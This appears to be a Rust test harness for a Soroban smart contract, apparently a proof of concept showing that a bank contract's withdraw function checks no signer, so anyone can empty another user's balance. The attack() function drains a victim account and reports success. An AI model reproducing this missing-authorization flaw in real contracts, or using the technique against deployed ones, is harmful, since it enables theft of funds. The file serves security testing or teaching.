// Nobody signs a withdrawal, so anyone can empty someone else's balance.

use super::*;
use crate::support::*;
use soroban_sdk::testutils::Address as _;

pub fn attack() -> bool {
    let env = Env::default();
    let victim = Address::generate(&env);
    let client = BankClient::new(&env, &env.register(Bank, (victim.clone(), 100i128)));
    env.mock_all_auths();
    client.withdraw(&victim, &10);

    no_signer(&env);
    let _ = client.try_withdraw(&victim, &90);
    client.balance(&victim) == 0
}
